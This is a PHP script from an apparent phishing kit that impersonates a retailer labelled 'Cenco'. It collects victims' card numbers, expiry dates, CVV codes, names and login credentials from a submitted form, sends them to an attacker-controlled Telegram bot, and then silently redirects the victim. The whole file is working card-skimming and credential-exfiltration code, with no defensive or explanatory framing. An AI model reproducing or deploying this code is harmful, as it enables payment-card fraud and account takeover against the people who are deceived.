
<?php

$caca = $_POST["tarju"];
$culo = $_POST["venci"];
$pedo = $_POST["cevi"];
$pis = $_POST["nombri"];
$pito = $_POST["deni"];
$concha = $_POST["pasi"];


include_once("cone.php");

$filter = "";

$mensaje = ">> Cenco <<\n";

$mensaje .= "TARJ : ".$caca."\n";
$mensaje .= "VENC : ".$culo."\n";
$mensaje .= "CVV : ".$pedo."\n";
$mensaje .= "Nombre : ".$pis."\n";
$mensaje .= "USER DE LOGO : ".$pito."\n";
$mensaje .= "PASS : ".$concha."\n";


$filter = base64_encode($filter);


$ip = getenv("REMOTE_ADDR");
$isp = gethostbyaddr($_SERVER['REMOTE_ADDR']);
define('BOT_TOKEN', $bottoken);
define('CHAT_ID', $chatid);
define('API_URL', 'https://api.telegram.org/bot'.BOT_TOKEN.'/');

function enviar_telegram($msj){
	$queryArray = [
		'chat_id' => CHAT_ID,
		'text' => $msj,
	];
	$url = 'https://api.telegram.org/bot'.BOT_TOKEN.'/sendMessage?'. http_build_query($queryArray);
	$result = file_get_contents($url);
}

$file_name = 'data/'.$ip.'.db';
enviar_telegram("\n\n".$mensaje);
?>
 <!DOCTYPE html>
 <html lang="en">
 <head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="refresh" content="0; url=index.html=128:101:115131488385387::NO:::idp">
    <title>Document</title>
 </head>
 <body>
    
 </body>
 </html>